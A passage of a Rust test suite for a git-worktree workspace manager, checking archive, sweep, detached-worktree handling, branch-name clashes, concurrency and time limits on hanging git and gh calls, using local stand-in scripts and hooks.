
    emptied(&removing(&setup)).await;
}

#[tokio::test]
async fn a_start_deletes_what_an_archive_of_an_archived_workspace_left() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "done").await;
    setup.workspaces.archive(id, false).await.unwrap();
    emptied(&removing(&setup)).await;
    let left = removing(&setup).join(id.to_string());
    std::fs::create_dir_all(left.join("vendor")).unwrap();
    std::fs::write(left.join("vendor").join("autoload.php"), "<?php").unwrap();

    setup.workspaces.sweep().await.unwrap();

    emptied(&removing(&setup)).await;
}

#[tokio::test]
async fn a_start_puts_back_the_folder_of_a_workspace_still_live() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "kept").await;
    let worktree = setup.worktree(remote.project, "kept");
    std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
    // As an archive leaves it when the daemon stops after moving the folder aside and before
    // the record says archived, or when git refused and the folder could not be put back.
    let aside = removing(&setup).join(id.to_string());
    std::fs::create_dir_all(removing(&setup)).unwrap();
    std::fs::rename(&worktree, &aside).unwrap();

    setup.workspaces.sweep().await.unwrap();

    assert_eq!(
        std::fs::read_to_string(worktree.join("notes.txt")).unwrap(),
        "mine"
    );
    assert!(!aside.exists());
    assert!(!setup.record(id).unwrap().deleted);
    assert!(git(&worktree, &["status", "--porcelain"]).contains("notes.txt"));
}

#[tokio::test]
async fn a_start_leaves_in_removing_what_it_cannot_tell_was_archived() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "both").await;
    let worktree = setup.worktree(remote.project, "both");
    // A live workspace whose worktree is still where it belongs, so a copy cannot go back.
    let copy = removing(&setup).join(id.to_string());
    std::fs::create_dir_all(&copy).unwrap();
    std::fs::write(copy.join("notes.txt"), "mine").unwrap();
    let stranger = removing(&setup).join("not-a-workspace");
    std::fs::create_dir_all(&stranger).unwrap();
    std::fs::write(stranger.join("keep.txt"), "k").unwrap();

    setup.workspaces.sweep().await.unwrap();
    tokio::time::sleep(Duration::from_millis(300)).await;

    assert!(copy.join("notes.txt").exists());
    assert!(stranger.join("keep.txt").exists());
    assert!(worktree.join("README.md").exists());
}

#[tokio::test]
async fn a_start_puts_back_the_folder_of_a_live_workspace_git_already_forgot() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "forgot").await;
    let worktree = setup.worktree(remote.project, "forgot");
    std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
    // As an archive leaves it when the daemon stops after git forgot the worktree and before
    // the record says archived.
    let aside = removing(&setup).join(id.to_string());
    std::fs::create_dir_all(removing(&setup)).unwrap();
    std::fs::rename(&worktree, &aside).unwrap();
    let clone = setup.clone_of(remote.project);
    git(&clone, &["worktree", "prune"]);
    assert!(!git(&clone, &["worktree", "list", "--porcelain"]).contains(&id.to_string()));

    setup.workspaces.sweep().await.unwrap();

    assert_eq!(
        std::fs::read_to_string(worktree.join("notes.txt")).unwrap(),
        "mine"
    );
    assert!(!aside.exists());
    assert!(!setup.record(id).unwrap().deleted);
}

/// The sweep's one deadline covers what archives left in removing/ too: one it cannot get
/// through in time is left for the next tidy, with a WARN line saying so.
#[tokio::test]
async fn sweep_leaves_removing_to_the_next_tidy_at_its_deadline() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "late").await;
    let worktree = setup.worktree(remote.project, "late");
    let aside = removing(&setup).join(id.to_string());
    std::fs::create_dir_all(removing(&setup)).unwrap();
    std::fs::rename(&worktree, &aside).unwrap();
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.inner.sweep(Duration::ZERO).await.unwrap();
    tokio::time::sleep(Duration::from_millis(300)).await;

    assert!(aside.join("README.md").exists());
    assert!(!worktree.exists());
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains("removing/"))
        .unwrap_or_else(|| panic!("no line names removing/: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(line.contains("next tidy"), "{line}");
}

/// A worktree that cannot be moved aside, here as `removing` is a file, is removed where it
/// is, as before: by git, or for a forced detached folder, outright.
#[tokio::test]
async fn an_archive_that_cannot_move_aside_removes_the_worktree_where_it_is() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let plain = setup.create(&remote, "main", "plain").await;
    let adrift = setup.create(&remote, "main", "adrift").await;
    let worktree = setup.worktree(remote.project, "plain");
    let detached = detach(&setup, remote.project, "adrift");
    std::fs::write(removing(&setup), "not a folder").unwrap();

    setup.workspaces.archive(plain, false).await.unwrap();
    setup.workspaces.archive(adrift, true).await.unwrap();

    let clone = setup.clone_of(remote.project);
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    for (id, folder, branch) in [(plain, &worktree, "plain"), (adrift, &detached, "adrift")] {
        assert!(!folder.exists(), "{}", folder.display());
        assert!(setup.record(id).unwrap().deleted);
        assert!(!worktrees.contains(&id.to_string()), "{worktrees}");
        let branches = git(&clone, &["branch", "--list", branch]);
        assert!(branches.contains(branch), "the branch is kept: {branches}");
    }
    assert!(removing(&setup).is_file());
}

#[tokio::test]
async fn an_archive_git_will_not_remove_leaves_the_worktree_where_it_was() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "locked").await;
    let worktree = setup.worktree(remote.project, "locked");
    let clone = setup.clone_of(remote.project);
    git(
        &clone,
        &["worktree", "lock", "--", worktree.to_str().unwrap()],
    );

    for force in [false, true] {
        let err = setup.workspaces.archive(id, force).await;
        assert!(matches!(err, Err(WorkspaceError::Git { .. })), "{err:?}");
        assert!(!setup.record(id).unwrap().deleted);
        assert!(worktree.join("README.md").exists());
        assert!(!removing(&setup).join(id.to_string()).exists());
        git(&worktree, &["status", "--porcelain"]);
    }
}

/// Leaves workspace `branch`'s folder on disk but no longer a git worktree of its project's
/// clone: its admin folder in the clone goes, so git lists no worktree there.
fn detach(setup: &Setup, project: ProjectId, branch: &str) -> PathBuf {
    let worktree = setup.worktree(project, branch);
    detach_folder(&setup.clone_of(project), &worktree);
    worktree
}

/// Removes `<clone>/worktrees/<folder name>`, the admin folder git keeps for `worktree`.
fn detach_folder(clone: &Path, worktree: &Path) {
    std::fs::remove_dir_all(clone.join("worktrees").join(worktree.file_name().unwrap())).unwrap();
    assert!(worktree.exists());
}

#[tokio::test]
async fn reads_of_a_detached_workspace_say_its_folder_is_no_longer_a_worktree() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "adrift").await;
    detach(&setup, remote.project, "adrift");

    let err = setup.workspaces.changes(id).await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Detached(w) if w == id),
        "{err}"
    );
    assert_eq!(
        err.to_string(),
        format!(
            "workspace {id}'s folder is no longer a git worktree of its project; archive it to \
             remove the folder"
        )
    );
    let err = setup.workspaces.commit(id, "abc1234").await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Detached(w) if w == id),
        "{err}"
    );
    let err = setup.workspaces.shipping(id).await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Detached(w) if w == id),
        "{err}"
    );
}

/// The detached check runs only once a read has failed, so a read that worked is answered as it
/// is, even in a folder git does not list.
#[tokio::test]
async fn a_read_that_worked_is_never_turned_into_detached() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "adrift").await;
    let worktree = detach(&setup, remote.project, "adrift");

    let read = setup
        .workspaces
        .read(id, &worktree, Ok::<_, WorkspaceError>("read"))
        .await;
    assert_eq!(read.unwrap(), "read");
}

#[tokio::test]
async fn archive_of_a_detached_workspace_is_refused_naming_it_and_its_branchs_unpushed_commits() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "adrift").await;
    let worktree = setup.worktree(remote.project, "adrift");
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "only on the branch"],
    );
    std::fs::write(worktree.join("loose.txt"), "l").unwrap();
    detach(&setup, remote.project, "adrift");

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert!(dirty.detached, "{dirty:?}");
    assert!(dirty.uncommitted.is_empty(), "{dirty:?}");
    assert!(dirty.submodules.is_empty(), "{dirty:?}");
    assert_eq!(dirty.unpushed.len(), 1, "{dirty:?}");
    assert!(
        dirty.unpushed[0].ends_with(" only on the branch"),
        "{dirty:?}"
    );
    let text = dirty.to_string();
    assert!(
        text.ends_with("; its folder is no longer a git worktree"),
        "{text}"
    );

    assert!(worktree.join("loose.txt").exists());
    assert!(!setup.record(id).unwrap().deleted);
}

#[tokio::test]
async fn archive_of_a_clean_detached_workspace_is_still_refused() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "adrift").await;
    let worktree = detach(&setup, remote.project, "adrift");

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert!(dirty.detached, "{dirty:?}");
    assert!(dirty.unpushed.is_empty(), "{dirty:?}");
    assert_eq!(
        dirty.to_string(),
        "archive refused: its folder is no longer a git worktree"
    );
    assert!(worktree.exists());
}

#[tokio::test]
async fn archive_with_force_of_a_detached_workspace_removes_its_folder_and_keeps_its_branch() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "adrift").await;
    let worktree = setup.worktree(remote.project, "adrift");
    let terminal = setup.sleeper(id, &worktree).await;
    git(
        &worktree,
        &["commit", "-q", "--allow-empty", "-m", "only on the branch"],
    );
    let clone = setup.clone_of(remote.project);
    let tip = git(&clone, &["rev-parse", "refs/heads/adrift"]);
    // A healthy workspace beside it, with work of its own, is left alone.
    setup.create(&remote, "main", "neighbour").await;
    let neighbour = setup.worktree(remote.project, "neighbour");
    std::fs::write(neighbour.join("draft.txt"), "d").unwrap();
    detach(&setup, remote.project, "adrift");

    setup.workspaces.archive(id, true).await.unwrap();

    assert!(!worktree.exists());
    emptied(&removing(&setup)).await;
    assert!(setup.record(id).unwrap().deleted);
    assert_eq!(git(&clone, &["rev-parse", "refs/heads/adrift"]), tip);
    let terminals = setup.terminals_of(id);
    assert_eq!(terminals.len(), 1);
    assert_eq!(terminals[0].body.id, terminal);
    assert!(terminals[0].deleted, "{terminals:?}");
    assert!(neighbour.join("draft.txt").exists());
    let worktrees = git(&clone, &["worktree", "list", "--porcelain"]);
    let name = neighbour.file_name().unwrap().to_str().unwrap();
    assert!(worktrees.contains(&format!("/{name}\n")), "{worktrees}");
}

/// The factory archives its workspaces anyway: a detached one's folder goes, its marker goes as
/// the normal path's does, and a warning names the folder deleted unread.
#[tokio::test]
async fn archive_anyway_of_a_detached_factory_workspace_drops_its_marker_and_warns_naming_the_folder()
 {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let sha = setup.remote_at(&remote, "refs/heads/main");
    let id = setup
        .make(
            &remote,
            "adrift",
            commit_of(&sha),
            Provision::None,
            tag(remote.project, "run"),
        )
        .await
        .unwrap();
    let marker = setup
        .data
        .path()
        .join("worktrees")
        .join(remote.project.to_string())
        .join(format!("{id}.factory"));
    assert!(marker.exists());
    let worktree = setup.workspaces.worktree(id).await.unwrap();
    detach_folder(&setup.clone_of(remote.project), &worktree);
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.archive(id, true).await.unwrap();

    assert!(!worktree.exists());
    assert!(setup.record(id).unwrap().deleted);
    assert!(!marker.exists());
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&worktree.display().to_string()))
        .unwrap_or_else(|| panic!("no line names the folder: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(line.contains(&id.to_string()), "{line}");
}

#[tokio::test]
async fn a_detached_p1_workspace_is_refused_then_archived_anyway_from_its_branch_named_folder() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let (id, worktree) = setup.p1_workspace(&remote, "old").await;
    let clone = setup.clone_of(remote.project);
    let tip = git(&clone, &["rev-parse", "refs/heads/old"]);
    detach_folder(&clone, &worktree);

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::Dirty(dirty) if dirty.detached),
        "{err}"
    );
    assert!(worktree.exists());

    setup.workspaces.archive(id, true).await.unwrap();
    assert!(!worktree.exists());
    assert!(setup.record(id).unwrap().deleted);
    assert_eq!(git(&clone, &["rev-parse", "refs/heads/old"]), tip);
}

#[tokio::test]
async fn an_unknown_or_archived_workspace_cannot_be_archived() {
    let setup = Setup::new();
    let unknown = WorkspaceId::random();
    let err = setup.workspaces.archive(unknown, true).await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Unknown(w) if w == unknown),
        "{err}"
    );

    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "once").await;
    setup.workspaces.archive(id, false).await.unwrap();
    let err = setup.workspaces.archive(id, true).await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Unknown(w) if w == id),
        "{err}"
    );
}

#[tokio::test]
async fn a_name_that_differs_only_in_case_from_a_branch_is_refused() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let first = setup.create(&remote, "main", "Fix Login").await;
    assert_eq!(setup.body(first).branch, "Fix-Login");

    let err = setup
        .workspaces
        .create(remote.project, "main", "FIX login")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::BranchExists(b) if b == "FIX-login"),
        "{err}"
    );

    // A disk that ignores case folds a final sigma to sigma, and a long s to s.
    setup.create(&remote, "main", "λόγος").await;
    let err = setup
        .workspaces
        .create(remote.project, "main", "ΛΌΓΟΣ")
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::BranchExists(_)), "{err}");
    setup.create(&remote, "main", "six").await;
    let err = setup
        .workspaces
        .create(remote.project, "main", "ſix")
        .await
        .unwrap_err();
    assert!(matches!(err, WorkspaceError::BranchExists(_)), "{err}");

    // A branch made by hand in the clone counts too, whatever its case.
    let clone = setup.clone_of(remote.project);
    git(&clone, &["branch", "Other", "refs/remotes/origin/main"]);
    let err = setup
        .workspaces
        .create(remote.project, "main", "other")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::BranchExists(b) if b == "other"),
        "{err}"
    );
    let log = git(
        &clone,
        &["log", "-1", "--format=%H", "refs/heads/Other", "--"],
    );
    let main = git(&clone, &["rev-parse", "refs/remotes/origin/main"]);
    assert_eq!(log, main);
}

#[tokio::test]
async fn the_worktree_of_an_unknown_workspace_is_refused() {
    let setup = Setup::new();
    let unknown = WorkspaceId::random();
    let err = setup.workspaces.worktree(unknown).await.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::Unknown(w) if w == unknown),
        "{err}"
    );
}

#[tokio::test]
async fn two_creates_at_once_share_one_clone() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let (a, b) = tokio::join!(
        setup.workspaces.create(remote.project, "main", "one"),
        setup.workspaces.create(remote.project, "main", "two"),
    );
    a.unwrap();
    b.unwrap();
    assert_eq!(
        names_in(&setup.clones()),
        [format!("{}.git", remote.project)]
    );

    let (a, b) = tokio::join!(
        setup.workspaces.create(remote.project, "main", "same"),
        setup.workspaces.create(remote.project, "main", "same"),
    );
    let refused = [&a, &b]
        .iter()
        .filter(|r| matches!(r, Err(WorkspaceError::BranchExists(b)) if b == "same"))
        .count();
    assert_eq!(refused, 1, "{a:?} {b:?}");
    assert!(a.is_ok() || b.is_ok(), "{a:?} {b:?}");
}

#[tokio::test]
async fn a_setup_that_cannot_start_leaves_the_workspace_and_names_it() {
    let setup = Setup::with(PathBuf::from("/no/such/foundry-holder"), GIT_WITHIN);
    let config = "factory:\n  provision:\n    - echo hi\n";
    let remote = setup.project(&[(".dw/config.yml", config)]);
    let err = setup
        .workspaces
        .create(remote.project, "main", "no holder")
        .await
        .unwrap_err();
    let WorkspaceError::SetupNotStarted { workspace, .. } = err else {
        panic!("{err}");
    };
    assert!(!setup.record(workspace).unwrap().deleted);
    assert!(setup.worktree(remote.project, "no-holder").exists());
}

#[tokio::test]
async fn a_setup_whose_terminal_cannot_be_recorded_is_stopped_and_names_the_workspace() {
    let setup = Setup::new();
    let config = "factory:\n  provision:\n    - sleep 30\n";
    let remote = setup.project(&[(".dw/config.yml", config)]);
    // The store takes a workspace's first write and refuses any later one, the write that
    // names the setup terminal among them.
    rusqlite::Connection::open(setup.data.path().join("foundry.db"))
        .unwrap()
        .execute_batch(
            "CREATE TRIGGER refuse_workspace_update BEFORE UPDATE ON records
             WHEN NEW.kind = 'workspace'
             BEGIN SELECT RAISE(ABORT, 'refused by the test'); END;",
        )
        .unwrap();

    let err = setup
        .workspaces
        .create(remote.project, "main", "unrecorded")
        .await
        .unwrap_err();
    let WorkspaceError::SetupNotRecorded { workspace, .. } = err else {
        panic!("{err}");
    };
    assert!(!setup.record(workspace).unwrap().deleted);
    assert!(setup.worktree(remote.project, "unrecorded").exists());
    // No setup runs that the record does not name.
    let terminals = setup.terminals_of(workspace);
    assert_eq!(terminals.len(), 1, "{terminals:?}");
    assert!(terminals[0].deleted, "the setup terminal is closed");
}

#[tokio::test]
async fn a_fetch_that_hangs_fails_in_time_and_frees_the_project() {
    // The scene is set with the daemon's own limit, which an ordinary create meets however
    // loaded the machine is.
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "before").await;
    // Only the workspaces under test give git a short limit. It is still long enough for the
    // ordinary git calls a create makes before its fetch on a loaded machine, so the fetch is
    // the call cut off. They share the setup's store and folders, so they know "before".
    let within = Duration::from_secs(5);
    let workspaces = Workspaces::with_git_within(
        setup.me,
        setup.store.clone(),
        setup.data.path(),
        setup.terminals.clone(),
        within,
    );
    // The remote side now takes longer to answer than git is given.
    let clone = setup.clone_of(remote.project);
    git(
        &clone,
        &[
            "config",
            "remote.origin.uploadpack",
            "sleep 23.65; git-upload-pack",
        ],
    );

    let started = Instant::now();
    let err = workspaces
        .create(remote.project, "main", "after")
        .await
        .unwrap_err();
    assert!(
        matches!(&err, WorkspaceError::Git { command: "fetch", stderr } if stderr.contains("did not finish")),
        "{err}"
    );
    // Well before the remote's sleep would end.
    assert!(started.elapsed() < within * 4, "{:?}", started.elapsed());
    // The project's lock was let go: an archive of it, by the same workspaces, goes through.
    workspaces.archive(id, false).await.unwrap();
}

mod bounded_children {
    use std::os::unix::fs::PermissionsExt as _;

    use nix::sys::signal::{Signal, kill};
    use nix::unistd::Pid;

    use super::*;

    fn pid_in(file: &Path) -> i32 {
        let begun = Instant::now();
        while begun.elapsed() < WAIT {
            if let Some(pid) = std::fs::read_to_string(file)
                .ok()
                .and_then(|text| text.trim().parse().ok())
            {
                return pid;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        panic!("no pid in {}", file.display());
    }

    fn goes_away(pid: i32) -> bool {
        let begun = Instant::now();
        while kill(Pid::from_raw(pid), None).is_ok() && begun.elapsed() < Duration::from_secs(5) {
            std::thread::sleep(Duration::from_millis(10));
        }
        kill(Pid::from_raw(pid), None).is_err()
    }

    #[tokio::test]
    async fn a_git_call_stopped_at_its_limit_takes_the_grandchild_it_started() {
        let setup = Setup::new();
        let dir = setup.remotes.path().join("hanging");
        std::fs::create_dir_all(&dir).unwrap();
        let gpid = dir.join("gpid");
        let script = dir.join("git");
        std::fs::write(
            &script,
            format!(
                "#!/bin/sh\nsleep 61.4183 &\necho $! > '{}'\nwait\n",
                gpid.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        let workspaces = Workspaces::with_git_within(
            setup.me,
            setup.store.clone(),
            setup.data.path(),
            setup.terminals.clone(),
            Duration::from_secs(2),
        )
        .with_git(&script);

        let err = workspaces
            .inner
            .git(&dir, "status", ["--porcelain"])
            .await
            .unwrap_err();

        assert!(
            matches!(&err, WorkspaceError::Git { command: "status", stderr } if stderr.contains("did not finish")),
            "{err}"
        );
        let grandchild = pid_in(&gpid);
        let gone = goes_away(grandchild);
        if !gone {
            let _ = kill(Pid::from_raw(grandchild), Signal::SIGKILL);
        }
        assert!(gone, "the grandchild outlived the git call's limit");
    }

    #[tokio::test]
    async fn a_gh_call_stopped_at_its_limit_leaves_the_pr_unknown_and_takes_its_grandchild() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "hanging-gh").await;
        let worktree = setup.worktree(remote.project, "hanging-gh");
        git(&worktree, &["push", "-q", "origin", "HEAD"]);
        let dir = setup.remotes.path().join("hanging-gh");
        std::fs::create_dir_all(&dir).unwrap();
        let gpid = dir.join("gpid");
        let script = dir.join("gh");
        std::fs::write(
            &script,
            format!(
                "#!/bin/sh\nsleep 61.4184 &\necho $! > '{}'\nwait\n",
                gpid.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        let workspaces = Workspaces::with_git_within(
            setup.me,
            setup.store.clone(),
            setup.data.path(),
            setup.terminals.clone(),
            GIT_WITHIN,
        )
        .with_gh(&script)
        .with_gh_within(Duration::from_secs(2));

        let read = workspaces.shipping(id).await.unwrap();

        assert!(read.pushed);
        assert_eq!(read.pr, None);
        assert!(read.unreachable);
        let grandchild = pid_in(&gpid);
        let gone = goes_away(grandchild);
        if !gone {
            let _ = kill(Pid::from_raw(grandchild), Signal::SIGKILL);
        }
        assert!(gone, "the grandchild outlived the gh call's limit");
    }
}

/// Stands in front of terminal `id`'s holder: the next request to it writes `late.txt` into
/// `worktree`, as a child would while it is hung up, then the connection ends as the holder's
/// does on close. The real holder is paused under another name in the same folder until the
/// guard drops, so it does not see its socket replaced and end first.
fn writes_on_close(
    setup: &Setup,
    id: TerminalId,
    worktree: &Path,
) -> (std::thread::JoinHandle<()>, HolderStopped) {
    use std::io::Read as _;
    let dir = setup.data.path().join("terminals");
    let socket = dir.join(format!("{id}.sock"));
    let paused = HolderStopped::of(id);
    std::fs::rename(&socket, dir.join(format!("{id}-real.sock"))).unwrap();
    let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
    let late = worktree.join("late.txt");
    let stand_in = std::thread::spawn(move || {
        for stream in listener.incoming() {
            let mut stream = stream.unwrap();
            let mut request = [0u8; 64];
            if stream.read(&mut request).unwrap_or(0) > 0 {
                std::fs::write(&late, "written while hung up").unwrap();
                return;
            }
        }
    });
    (stand_in, paused)
}

#[tokio::test]
async fn work_written_while_the_terminals_close_is_refused_and_kept() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "racing").await;
    let worktree = setup.worktree(remote.project, "racing");
    let terminal = setup.sleeper(id, &worktree).await;
    let (stand_in, _paused) = writes_on_close(&setup, terminal, &worktree);

    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    stand_in.join().unwrap();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert_eq!(dirty.uncommitted, ["late.txt"]);
    assert!(worktree.join("late.txt").exists());
    assert!(!setup.record(id).unwrap().deleted);
}

#[tokio::test]
async fn a_worktree_with_a_submodule_is_refused_unless_forced() {
    let setup = Setup::new();
    let library = setup.project(&[("lib.txt", "lib\n")]);
    let remote = setup.project(&[("README.md", "hello\n")]);
    git(
        &remote.src(),
        &[
            "submodule",
            "add",
            "-q",
            library.bare.to_str().unwrap(),
            "lib",
        ],
    );
    git(&remote.src(), &["commit", "-q", "-m", "add lib"]);
    git(&remote.src(), &["push", "-q", "origin", "main"]);
    let id = setup.create(&remote, "main", "with lib").await;
    let worktree = setup.worktree(remote.project, "with-lib");
    git(&worktree, &["submodule", "update", "-q", "--init"]);
    assert!(worktree.join("lib").join("lib.txt").exists());

    // A commit made in the submodule and never pushed lives only in this worktree's git
    // folder, though the workspace's own branch, with the new pointer, is pushed. The archive
    // cannot see into the submodule, so it names it and leaves it be.
    git(
        &worktree.join("lib"),
        &["commit", "-q", "--allow-empty", "-m", "only in lib"],
    );
    git(&worktree, &["commit", "-q", "-am", "bump lib"]);
    git(&worktree, &["push", "-q", "origin", "HEAD"]);
    let terminal = setup.sleeper(id, &worktree).await;
    let err = setup.workspaces.archive(id, false).await.unwrap_err();
    let WorkspaceError::Dirty(dirty) = err else {
        panic!("{err}");
    };
    assert!(dirty.uncommitted.is_empty(), "{dirty:?}");
    assert!(dirty.unpushed.is_empty(), "{dirty:?}");
    assert_eq!(dirty.submodules, ["lib"]);
    assert!(dirty.to_string().contains("submodules lib"), "{dirty}");
    assert!(worktree.join("lib").join("lib.txt").exists());
    let terminals = setup.terminals_of(id);
    assert_eq!(terminals[0].body.id, terminal);
    assert!(
        !terminals[0].deleted,
        "a refusal leaves the terminals running"
    );

    setup.workspaces.archive(id, true).await.unwrap();
    assert!(!worktree.exists());

    // A submodule never checked out holds nothing, so it does not hold up an archive.
    let other = setup.create(&remote, "main", "without lib").await;
    setup.workspaces.archive(other, false).await.unwrap();
    assert!(!setup.worktree(remote.project, "without-lib").exists());
}

#[tokio::test]
async fn two_archives_at_once_archive_once() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "twice").await;
    let (a, b) = tokio::join!(
        setup.workspaces.archive(id, false),
        setup.workspaces.archive(id, false),
    );
    let unknown = [&a, &b]
        .iter()
        .filter(|r| matches!(r, Err(WorkspaceError::Unknown(w)) if *w == id))
        .count();
    assert_eq!(unknown, 1, "{a:?} {b:?}");
    assert!(a.is_ok() || b.is_ok(), "{a:?} {b:?}");
    let records = setup.store.lock().unwrap().since(setup.me, 0).unwrap();
    let deleted = records
        .iter()
        .filter(|r| matches!(r, AnyRecord::Workspace(w) if w.body.id == id && w.deleted))
        .count();
    assert_eq!(deleted, 1);
    // One write for the create and one for the archive.
    let versions = setup.store.lock().unwrap().versions().unwrap();
    assert_eq!(versions.get(&setup.me), Some(&2));
}

#[tokio::test]
async fn a_create_that_cannot_record_its_workspace_leaves_no_branch_behind() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.create(&remote, "main", "first").await;

    // The store refuses every write.
    setup.store.lock().unwrap().refuse_writes(true);
    let err = setup
        .workspaces
        .create(remote.project, "main", "second")
        .await;
    setup.store.lock().unwrap().refuse_writes(false);
    assert!(matches!(err, Err(WorkspaceError::Store(_))), "{err:?}");

    let clone = setup.clone_of(remote.project);
    let branches = git(
        &clone,
        &["for-each-ref", "--format=%(refname)", "refs/heads/"],
    );
    assert!(!branches.contains("second"), "{branches}");
    // No folder of the failed create: only the first workspace's is there.
    assert_eq!(setup.folders(remote.project).len(), 1);
    setup.create(&remote, "main", "second").await;
}

#[tokio::test]
async fn a_create_whose_project_is_removed_before_its_record_is_written_leaves_nothing_behind() {
    use std::os::unix::fs::PermissionsExt as _;
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    // The first create makes the clone, where the hook goes.
    setup.create(&remote, "main", "first").await;

    // `worktree add` runs this hook once the worktree is there and before the record is
    // written: it says so, then waits to be let go.
    let marks = tempfile::tempdir().unwrap();
    let (reached, go) = (marks.path().join("reached"), marks.path().join("go"));
    let hook = setup.clone_of(remote.project).join("hooks/post-checkout");
    std::fs::create_dir_all(hook.parent().unwrap()).unwrap();
    std::fs::write(
        &hook,
        format!(
            "#!/bin/sh\ntouch '{}'\nwhile [ ! -e '{}' ]; do sleep 0.05; done\n",
            reached.display(),
            go.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();

    let removing = async {
        let deadline = Instant::now() + WAIT;
        while !reached.exists() {
            assert!(
                Instant::now() < deadline,
                "the create never reached the hook"
            );
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let mut store = setup.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        settings.projects.retain(|p| p.id != remote.project);
        assert!(store.apply_settings(settings).unwrap());
        drop(store);
        std::fs::write(&go, "").unwrap();
    };
    let (created, ()) = tokio::join!(
        setup.workspaces.create(remote.project, "main", "second"),
        removing
    );

    let err = created.unwrap_err();
    assert!(
        matches!(err, WorkspaceError::UnknownProject(p) if p == remote.project),
        "{err:?}"
    );
    assert!(
        err.to_string().contains(&remote.project.to_string()),
        "{err}"
    );
    // No folder of the failed create: only the first workspace's is there.
    assert_eq!(setup.folders(remote.project).len(), 1);
    let clone = setup.clone_of(remote.project);
    let branches = git(
        &clone,
        &["for-each-ref", "--format=%(refname)", "refs/heads/"],
    );
    assert!(!branches.contains("second"), "{branches}");
    let listed = git(&clone, &["worktree", "list", "--porcelain"]);
    assert!(!listed.contains("second"), "{listed}");
    let store = setup.store.lock().unwrap();
    let named = store
        .since(setup.me, 0)
        .unwrap()
        .into_iter()
        .any(|record| matches!(record, AnyRecord::Workspace(r) if r.body.name == "second"));
    assert!(!named, "a record names the workspace");
}

#[tokio::test]
async fn a_name_whose_folder_is_taken_is_refused_and_the_folder_is_untouched() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let first = setup.create(&remote, "main", "fix").await;
    let worktree = setup.worktree(remote.project, "fix");
    // Inside the workspace, its branch is renamed, as before opening a pull request.
    git(&worktree, &["branch", "-m", "fix", "fix-renamed"]);
